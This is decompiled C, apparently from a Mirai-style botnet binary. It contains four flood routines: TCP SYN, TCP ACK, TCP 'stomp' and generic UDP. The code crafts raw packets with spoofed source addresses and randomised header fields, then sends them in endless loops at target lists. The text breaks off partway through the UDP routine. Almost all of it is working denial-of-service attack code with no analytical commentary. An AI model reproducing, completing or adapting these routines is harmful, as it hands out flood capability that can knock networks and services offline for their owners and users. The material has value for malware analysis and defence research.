// ---------------------------------------------------------
// Function: attack_tcp_syn @ 00014328
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void attack_tcp_syn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  undefined2 uVar13;
  void *pvVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  undefined1 *puVar19;
  uint uVar20;
  undefined4 uVar21;
  sockaddr *__addr;
  uint uVar22;
  void *__buf;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000148f0;
  pvVar14 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar5 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar7 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar18 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        do {
          iVar18 = local_30;
          puVar19 = (undefined1 *)calloc(0x80,1);
          *puVar19 = 0x45;
          *(undefined2 *)(puVar19 + 2) = 0x3c00;
          if (cVar3 != '\0') {
            *(undefined2 *)(puVar19 + 6) = 0x40;
          }
          *(undefined1 **)((int)pvVar14 + iVar18 * 4) = puVar19;
          puVar19[1] = uVar1;
          *(ushort *)(puVar19 + 4) = uVar4 << 8 | uVar4 >> 8;
          puVar19[8] = uVar2;
          uVar21 = *(undefined4 *)(iVar18 * 0x18 + param_2 + 0x10);
          *(int *)(puVar19 + 0xc) = iVar17;
          *(ushort *)(puVar19 + 0x14) = uVar5 << 8 | uVar5 >> 8;
          *(undefined4 *)(puVar19 + 0x10) = uVar21;
          *(uint *)(puVar19 + 0x18) = (uVar15 & 0xff) << 8 | uVar15 >> 8 & 0xff;
          *(ushort *)(puVar19 + 0x16) = uVar6 << 8 | uVar6 >> 8;
          *(ushort *)(puVar19 + 0x20) =
               (uVar12 & 1) << 8 | 0xa0 | (uVar11 & 1) << 9 | (uVar10 & 1) << 10 |
               (uVar9 & 1) << 0xb | (uVar8 & 1) << 0xc | (uVar7 & 1) << 0xd |
               *(ushort *)(puVar19 + 0x20) & 0xc00f;
          puVar19[9] = 6;
          *(undefined2 *)(puVar19 + 0x28) = 0x402;
          uVar20 = rand_next();
          *(undefined4 *)(puVar19 + 0x2c) = 0xa080204;
          uVar20 = (uVar20 & 0xf) + 0x578;
          *(ushort *)(puVar19 + 0x2a) = (ushort)((uVar20 & 0xff) << 8) | (ushort)(uVar20 >> 8);
          uVar21 = rand_next();
          *(undefined4 *)(puVar19 + 0x30) = uVar21;
          local_30 = local_30 + 1;
          *(undefined4 *)(puVar19 + 0x38) = 0x6030301;
          *(undefined4 *)(puVar19 + 0x34) = 0;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar18 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar14 + local_30 * 4);
          if (*(byte *)(iVar18 + 0x14) < 0x20) {
            uVar22 = *(uint *)(iVar18 + 0x10);
            uVar20 = rand_next();
            uVar20 = (uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8 |
                     uVar22 >> 0x18) + (uVar20 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar20 * 0x1000000 | (uVar20 >> 8 & 0xff) << 0x10 | (uVar20 >> 0x10 & 0xff) << 8 |
                 uVar20 >> 0x18;
          }
          if (iVar17 == -1) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar21;
          }
          if (uVar4 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar13;
          }
          if (uVar5 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar13;
          }
          if (uVar6 == 0xffff) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar13;
          }
          if (uVar15 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar21;
          }
          if (iVar16 == 0xffff) {
            uVar21 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar21;
          }
          if ((uVar7 & 0xff) != 0) {
            uVar13 = rand_next();
            *(undefined2 *)((int)__buf + 0x26) = uVar13;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar13 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar13;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar13 = checksum_tcpudp(__buf,(int)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((int)__buf + 0x24) = uVar13;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c != *DAT_000148f0) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}

// ---------------------------------------------------------
// Function: attack_tcp_ack @ 000148f4
// ---------------------------------------------------------

/* WARNING: Type propagation algorithm not settling */

void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  byte bVar4;
  char cVar5;
  undefined2 uVar6;
  void *pvVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int __fd;
  int iVar20;
  undefined1 *puVar21;
  undefined4 uVar22;
  uint uVar23;
  uint uVar24;
  uint uVar25;
  uint uVar26;
  uint uVar27;
  uint uVar28;
  sockaddr *__addr;
  uint uVar29;
  void *__buf;
  uint uVar30;
  int local_30;
  int local_2c;
  
  local_2c = *DAT_000151f4;
  pvVar7 = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar8 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar9 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar12 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar13 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar15 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar16 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar17 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0x10,0);
  uVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_30 = 1;
    iVar20 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar20 != -1) {
      local_30 = 0;
      if (param_1 != 0) {
        uVar13 = uVar13 & 1;
        uVar14 = uVar14 & 1;
        uVar16 = uVar16 & 1;
        uVar17 = uVar17 & 1;
        uVar23 = (uVar18 & 0xffff) + 0x28;
        uVar24 = (uVar23 & 0xff) << 8 | uVar23 >> 8 & 0xff;
        uVar25 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar26 = (uVar8 & 0xff) << 8 | (uVar8 & 0xffff) >> 8;
        uVar27 = (uVar10 & 0xff) << 8 | (uVar10 & 0xffff) >> 8;
        uVar30 = uVar24 | uVar26 << 0x10;
        uVar28 = (uVar11 & 0xff) << 8 | uVar11 >> 8 & 0xff;
        uVar29 = uVar25 | uVar27 << 0x10;
        uVar23 = uVar15 & 1;
        if (cVar3 == '\0') {
          if ((uVar15 & 0xff) == 0) {
            do {
              iVar20 = local_30;
              puVar21 = (undefined1 *)calloc(0x5e6,1);
              *puVar21 = 0x45;
              *(uint *)(puVar21 + 0x14) = uVar29;
              *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
              puVar21[1] = uVar1;
              *(uint *)(puVar21 + 2) = uVar30;
              puVar21[8] = uVar2;
              *(int *)(puVar21 + 0xc) = iVar19;
              *(uint *)(puVar21 + 0x18) = uVar28;
              puVar21[0x21] =
                   puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                   (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
              *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
              puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
              puVar21[9] = 6;
              uVar6 = rand_next();
              *(undefined2 *)(puVar21 + 0x22) = uVar6;
              rand_str(puVar21 + 0x28,uVar18);
              local_30 = local_30 + 1;
            } while (local_30 < (int)param_1);
          }
          else {
            do {
              iVar20 = local_30;
              puVar21 = (undefined1 *)calloc(0x5e6,1);
              *puVar21 = 0x45;
              *(uint *)(puVar21 + 0x14) = uVar29;
              *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
              puVar21[1] = uVar1;
              *(uint *)(puVar21 + 2) = uVar30;
              puVar21[8] = uVar2;
              *(int *)(puVar21 + 0xc) = iVar19;
              *(uint *)(puVar21 + 0x18) = uVar28;
              puVar21[0x21] =
                   puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                   (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
              *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
              puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
              puVar21[9] = 6;
              uVar6 = rand_next();
              *(undefined2 *)(puVar21 + 0x22) = uVar6;
              puVar21[0x21] = puVar21[0x21] | 8;
              rand_str(puVar21 + 0x28,uVar18);
              local_30 = local_30 + 1;
            } while (local_30 < (int)param_1);
          }
        }
        else if ((uVar15 & 0xff) == 0) {
          do {
            iVar20 = local_30;
            puVar21 = (undefined1 *)calloc(0x5e6,1);
            *puVar21 = 0x45;
            *(uint *)(puVar21 + 0x14) = uVar29;
            *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
            puVar21[1] = uVar1;
            *(uint *)(puVar21 + 2) = uVar30;
            puVar21[8] = uVar2;
            *(int *)(puVar21 + 0xc) = iVar19;
            *(uint *)(puVar21 + 0x18) = uVar28;
            puVar21[0x21] =
                 puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                 (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
            *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
            puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
            *(undefined2 *)(puVar21 + 6) = 0x40;
            puVar21[9] = 6;
            uVar6 = rand_next();
            *(undefined2 *)(puVar21 + 0x22) = uVar6;
            rand_str(puVar21 + 0x28,uVar18);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        }
        else {
          do {
            iVar20 = local_30;
            puVar21 = (undefined1 *)calloc(0x5e6,1);
            *(short *)(puVar21 + 4) = (short)uVar26;
            *(short *)(puVar21 + 0x14) = (short)uVar25;
            *(undefined1 **)((int)pvVar7 + iVar20 * 4) = puVar21;
            *puVar21 = 0x45;
            puVar21[1] = uVar1;
            *(short *)(puVar21 + 2) = (short)uVar24;
            puVar21[8] = uVar2;
            *(int *)(puVar21 + 0xc) = iVar19;
            *(uint *)(puVar21 + 0x18) = uVar28;
            *(short *)(puVar21 + 0x16) = (short)uVar27;
            puVar21[0x21] =
                 puVar21[0x21] & 0xc0 | (byte)(uVar13 << 5) | (byte)(uVar14 << 4) |
                 (byte)(uVar23 << 3) | (byte)(uVar16 << 2) | (byte)(uVar17 << 1) | bVar4 & 1;
            *(undefined4 *)(puVar21 + 0x10) = *(undefined4 *)(iVar20 * 0x18 + param_2 + 0x10);
            puVar21[0x20] = puVar21[0x20] & 0xf | 0x50;
            *(undefined2 *)(puVar21 + 6) = 0x40;
            puVar21[9] = 6;
            uVar6 = rand_next();
            *(undefined2 *)(puVar21 + 0x22) = uVar6;
            puVar21[0x21] = puVar21[0x21] | 8;
            rand_str(puVar21 + 0x28,uVar18);
            local_30 = local_30 + 1;
          } while (local_30 < (int)param_1);
        }
      }
      uVar13 = (uVar18 & 0xffff) + 0x14;
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar20 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar7 + local_30 * 4);
          if (*(byte *)(iVar20 + 0x14) < 0x20) {
            uVar15 = *(uint *)(iVar20 + 0x10);
            uVar14 = rand_next();
            uVar14 = (uVar15 << 0x18 | (uVar15 >> 8 & 0xff) << 0x10 | (uVar15 >> 0x10 & 0xff) << 8 |
                     uVar15 >> 0x18) + (uVar14 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar14 * 0x1000000 | (uVar14 >> 8 & 0xff) << 0x10 | (uVar14 >> 0x10 & 0xff) << 8 |
                 uVar14 >> 0x18;
          }
          if (iVar19 == -1) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0xc) = uVar22;
          }
          if ((uVar8 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if ((uVar9 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if ((uVar10 & 0xffff) == 0xffff) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          if (uVar11 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x18) = uVar22;
          }
          if (iVar12 == 0xffff) {
            uVar22 = rand_next();
            *(undefined4 *)((int)__buf + 0x1c) = uVar22;
          }
          if (cVar5 != '\0') {
            rand_str((int)__buf + 0x28,uVar18);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar13 & 0xff) << 8 | uVar13 >> 8 & 0xff,
                                  uVar18 + 0x14);
          *(undefined2 *)((int)__buf + 0x24) = uVar6;
          __addr = (sockaddr *)(local_30 * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,uVar18 + 0x28,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  if (local_2c == *DAT_000151f4) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: attack_tcp_stomp @ 000151f8
// ---------------------------------------------------------

void attack_tcp_stomp(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined2 uVar1;
  undefined4 uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  byte bVar10;
  byte bVar11;
  char cVar12;
  ushort uVar13;
  ushort uVar14;
  undefined2 uVar15;
  ushort uVar16;
  void *pvVar17;
  void *pvVar18;
  uint uVar19;
  int iVar20;
  int __fd;
  int iVar21;
  uint uVar22;
  time_t tVar23;
  time_t tVar24;
  undefined1 *puVar25;
  int iVar26;
  sockaddr *__addr;
  void *__buf;
  uint uVar27;
  uint __size;
  undefined1 *local_168;
  int local_154 [2];
  sockaddr local_14c;
  sockaddr sStack_13c;
  undefined1 auStack_12c [20];
  ushort local_118;
  byte local_10b;
  int local_2c;
  
  local_2c = *DAT_00015840;
  pvVar17 = calloc(param_1,0x10);
  pvVar18 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,1);
  uVar19 = attack_get_opt_int(param_3,param_4,7,0xffff);
  bVar6 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar8 = attack_get_opt_int(param_3,param_4,0xd,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar10 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar11 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar20 = attack_get_opt_int(param_3,param_4,0,0x300);
  cVar12 = attack_get_opt_int(param_3,param_4,1);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_154[0] = 1;
    iVar21 = setsockopt(__fd,0,3,local_154,4);
    if (iVar21 != -1) {
      local_154[0] = 0;
      if (param_1 != 0) {
        do {
          while (iVar21 = socket(2,1,0), iVar21 != -1) {
            uVar22 = fcntl(iVar21,3,0);
            fcntl(iVar21,4,uVar22 | 0x800);
            iVar26 = local_154[0] * 0x18 + param_2;
            local_14c.sa_family = 2;
            if (*(byte *)(iVar26 + 0x14) < 0x20) {
              uVar27 = *(uint *)(iVar26 + 0x10);
              uVar22 = rand_next();
              uVar22 = (uVar27 << 0x18 | (uVar27 >> 8 & 0xff) << 0x10 | (uVar27 >> 0x10 & 0xff) << 8
                       | uVar27 >> 0x18) +
                       (uVar22 >> *(sbyte *)(local_154[0] * 0x18 + param_2 + 0x14));
              local_14c.sa_data._2_4_ =
                   uVar22 * 0x1000000 | (uVar22 >> 8 & 0xff) << 0x10 | (uVar22 >> 0x10 & 0xff) << 8
                   | uVar22 >> 0x18;
            }
            else {
              local_14c.sa_data._2_4_ = *(uint *)(iVar26 + 0x10);
            }
            uVar16 = (ushort)((uVar19 & 0xff) << 8) | (ushort)(uVar19 >> 8) & 0xff;
            if ((uVar19 & 0xffff) == 0xffff) {
              uVar16 = rand_next();
            }
            local_14c.sa_data._0_2_ = uVar16;
            connect(iVar21,&local_14c,0x10);
            tVar23 = time((time_t *)0x0);
            do {
              local_154[1] = 0x10;
              uVar22 = recvfrom(__fd,auStack_12c,0x100,0x4000,&sStack_13c,
                                (socklen_t *)(local_154 + 1));
              uVar2 = local_14c.sa_data._2_4_;
              uVar15 = local_14c.sa_data._0_2_;
              iVar26 = local_154[0];
              if (uVar22 == 0xffffffff) goto LAB_0001554c;
              if (((sStack_13c.sa_data._2_4_ == local_14c.sa_data._2_4_) && (0x28 < uVar22)) &&
                 (local_118 == local_14c.sa_data._0_2_)) {
                if ((local_10b & 0x12) == 0x12) {
                  *(undefined4 *)((int)pvVar17 + local_154[0] * 0x10) = local_14c.sa_data._2_4_;
                  uVar22 = *(uint *)(local_168 + 8);
                  uVar27 = *(uint *)(local_168 + 4);
                  uVar22 = uVar22 << 0x18 | (uVar22 >> 8 & 0xff) << 0x10 |
                           (uVar22 >> 0x10 & 0xff) << 8 | uVar22 >> 0x18;
                  *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 8) = uVar22;
                  uVar27 = uVar27 << 0x18 | (uVar27 >> 8 & 0xff) << 0x10 |
                           (uVar27 >> 0x10 & 0xff) << 8 | uVar27 >> 0x18;
                  uVar1 = *(undefined2 *)(local_168 + 2);
                  __size = iVar20 + 0x28;
                  *(undefined2 *)((int)pvVar17 + local_154[0] * 0x10 + 0xc) = uVar1;
                  *(undefined2 *)((int)pvVar17 + local_154[0] * 0x10 + 0xe) =
                       local_14c.sa_data._0_2_;
                  *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4) = uVar27;
                  puVar25 = (undefined1 *)malloc(__size);
                  *(undefined1 **)((int)pvVar18 + iVar26 * 4) = puVar25;
                  *puVar25 = 0x45;
                  uVar14 = uVar13 << 8 | uVar13 >> 8;
                  puVar25[1] = uVar3;
                  puVar25[8] = uVar4;
                  local_168 = puVar25 + 0x14;
                  *(uint *)(puVar25 + 0x18) = uVar22;
                  *(undefined2 *)(puVar25 + 0x14) = uVar1;
                  *(ushort *)(puVar25 + 2) =
                       (ushort)((__size & 0xff) << 8) | (ushort)(__size >> 8) & 0xff;
                  *(ushort *)(puVar25 + 0x20) = *(ushort *)(puVar25 + 0x20) & 0xee0f | 0x1180;
                  uVar16 = uVar14;
                  if (cVar5 != '\0') {
                    uVar16 = 0x40;
                  }
                  *(ushort *)(puVar25 + 4) = uVar14;
                  if (cVar5 != '\0') {
                    *(ushort *)(puVar25 + 6) = uVar16;
                  }
                  *(undefined4 *)(puVar25 + 0xc) = LOCAL_ADDR;
                  *(undefined4 *)(puVar25 + 0x10) = uVar2;
                  puVar25[9] = 6;
                  *(undefined2 *)(puVar25 + 0x16) = uVar15;
                  *(uint *)(puVar25 + 0x1c) = uVar27;
                  uVar15 = rand_next();
                  *(undefined2 *)(puVar25 + 0x22) = uVar15;
                  puVar25[0x21] =
                       bVar11 & 1 | (bVar10 & 1) << 1 | (bVar9 & 1) << 2 | (bVar8 & 1) << 3 |
                       (bVar7 & 1) << 4 | (bVar6 & 1) << 5 | puVar25[0x21] & 0xc0;
                  rand_str(puVar25 + 0x28,iVar20);
                  goto LAB_000156cc;
                }
                if ((local_10b & 5) != 0) break;
              }
              tVar24 = time((time_t *)0x0);
            } while (tVar24 - tVar23 < 0xb);
            close(iVar21);
          }
LAB_000156cc:
          local_154[0] = local_154[0] + 1;
        } while (local_154[0] < (int)param_1);
      }
      uVar19 = iVar20 + 0x14;
      do {
        do {
          local_154[0] = 0;
        } while (param_1 == 0);
        do {
          __buf = *(void **)((int)pvVar18 + local_154[0] * 4);
          if (uVar13 == 0xffff) {
            uVar15 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar15;
          }
          if (cVar12 != '\0') {
            rand_str((int)__buf + 0x28,iVar20);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar15 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar15;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar22 = *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4);
          uVar27 = *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 8);
          *(uint *)((int)__buf + 0x1c) = (uVar27 & 0xff) << 8 | uVar27 >> 8 & 0xff;
          *(uint *)((int)pvVar17 + local_154[0] * 0x10 + 4) = uVar22 + 1;
          *(uint *)((int)__buf + 0x18) = (uVar22 & 0xff) << 8 | uVar22 >> 8 & 0xff;
          uVar15 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar19 & 0xff) << 8 | uVar19 >> 8 & 0xff
                                   ,uVar19);
          *(undefined2 *)((int)__buf + 0x24) = uVar15;
          __addr = (sockaddr *)(local_154[0] * 0x18 + param_2);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar20 + 0x28,0x4000,__addr,0x10);
          local_154[0] = local_154[0] + 1;
        } while (local_154[0] < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
LAB_0001554c:
  if (local_2c == *DAT_00015840) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: attack_udp_generic @ 000159fc
// ---------------------------------------------------------

void attack_udp_generic(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  size_t sVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  undefined2 uVar7;
  void *pvVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  int __fd;
  int iVar14;
  undefined1 *puVar15;
  undefined4 uVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  uint uVar20;
  sockaddr *__addr;
  void *__buf;
  undefined4 *puVar21;
  size_t local_54;
  size_t local_30;
  int local_2c;
  
  local_2c = *DAT_00015f08;
  pvVar8 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar9 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  uVar10 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar11 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar12 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  iVar13 = attack_get_opt_int(param_3,param_4,0x19,LOCAL_ADDR);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar14 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar14 != -1) {
      uVar20 = 0x5b4;
      if ((uVar12 & 0xffff) < 0x5b4) {
        uVar20 = uVar12 & 0xffff;
      }
      local_30 = 0;
      if (param_1 != 0) {
        uVar12 = (uVar20 + 0x1c & 0xff) << 8 | uVar20 + 0x1c >> 8 & 0xff;
        uVar17 = (uVar10 & 0xff) << 8 | (uVar10 & 0xffff) >> 8;
        uVar18 = (uVar9 & 0xff) << 8 | (uVar9 & 0xffff) >> 8;
        uVar19 = (uVar11 & 0xff) << 8 | (uVar11 & 0xffff) >> 8;
        uVar1 = (ushort)((uVar20 + 8 & 0xff) << 8) | (ushort)(uVar20 + 8 >> 8) & 0xff;
        if (cVar5 == '\0') {
          puVar21 = (undefined4 *)((int)pvVar8 + -4);
          iVar14 = param_2;
          do {
            sVar2 = local_30;
            puVar15 = (undefined1 *)calloc(0x5e6,1);
            *puVar15 = 0x45;
            local_30 = sVar2 + 1;
            uVar16 = *(undefined4 *)(iVar14 + 0x10);
            iVar14 = iVar14 + 0x18;
            puVar15[8] = uVar4;
            *(undefined4 *)(puVar15 + 0x10) = uVar16;
            puVar21 = puVar21 + 1;
            *puVar21 = puVar15;
            puVar15[1] = uVar3;
            *(uint *)(puVar15 + 2) = uVar12 | uVar18 << 0x10;
            *(int *)(puVar15 + 0xc) = iVar13;
            *(uint *)(puVar15 + 0x14) = uVar17 | uVar19 << 0x10;
            *(ushort *)(puVar15 + 0x18) = uVar1;
            puVar15[9] = 0x11;
          } while (local_30 != param_1);
        }
        else {
          puVar21 = (undefined4 *)((int)pvVar8 + -4);
          iVar14 = param_2;
          do {
            sVar2 = local_30;
            puVar15 = (undefined1 *)calloc(0x5e6,1);
            puVar15[1] = uVar3;
            local_30 = sVar2 + 1;
            puVar15[8] = uVar4;
            *(int *)(puVar15 + 0xc) = iVar13;
            uVar16 = *(undefined4 *)(iVar14 + 0x10);
            *(short *)(puVar15 + 0x14) = (short)uVar17;
            *(undefined4 *)(puVar15 + 0x10) = uVar16;
            puVar21 = puVar21 + 1;
            *puVar21 = puVar15;
            *(undefined2 *)(puVar15 + 6) = 0x40;
            *puVar15 = 0x45;
            *(short *)(puVar15 + 2) = (short)uVar12;
            *(short *)(puVar15 + 4) = (short)uVar18;
            *(short *)(puVar15 + 0x16) = (short)uVar19;
            *(ushort *)(puVar15 + 0x18) = uVar1;
            puVar15[9] = 0x11;
            iVar14 = iVar14 + 0x18;
          } while (local_30 != param_1);
        }
      }
      local_54 = uVar20 + 0x1c;
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar14 = local_30 * 0x18 + param_2;
          __buf = *(void **)((int)pvVar8 + local_30 * 4);
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            uVar17 = *(uint *)(iVar14 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar17 << 0x18 | (uVar17 >> 8 & 0xff) << 0x10 | (uVar17 >> 0x10 & 0xff) << 8 |
                     uVar17 >> 0x18) + (uVar12 >> (uint)*(byte *)(local_30 * 0x18 + param_2 + 0x14))
            ;
            *(uint *)((int)__buf + 0x10) =
                 uVar12 * 0x1000000 | (uVar12 >> 8 & 0xff) << 0x10 | (uVar12 >> 0x10 & 0xff) << 8 |
                 uVar12 >> 0x18;
          }
          if (iVar13 == -1) {
